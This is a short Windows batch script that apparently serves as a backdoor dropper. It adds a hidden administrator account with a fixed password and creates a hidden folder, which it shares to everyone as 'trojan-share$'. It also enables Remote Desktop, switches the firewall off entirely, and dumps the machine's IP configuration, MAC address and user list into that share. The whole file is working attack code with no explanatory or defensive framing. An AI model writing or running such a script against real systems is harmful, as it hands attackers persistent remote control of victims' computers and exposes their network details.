@echo off
color 0
net user CERO 1090 /add
net localgroup administrators CERO /add
mkdir C:\Code1-folder
attrib C:\Code1-folder +h
net share trojan-share$=C:\Code1-folder /grant:CERO,full /grant:everyone,full
netsh advfirewall firewall set rule group="remote desktop" new enable=Yes
reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall set allprofile state off
ipconfig > C:\Code1-folder\%computername%.txt
getmac >> C:\Code1-folder\%computername%.txt
net user >> C:\Code1-folder\%computername%.txt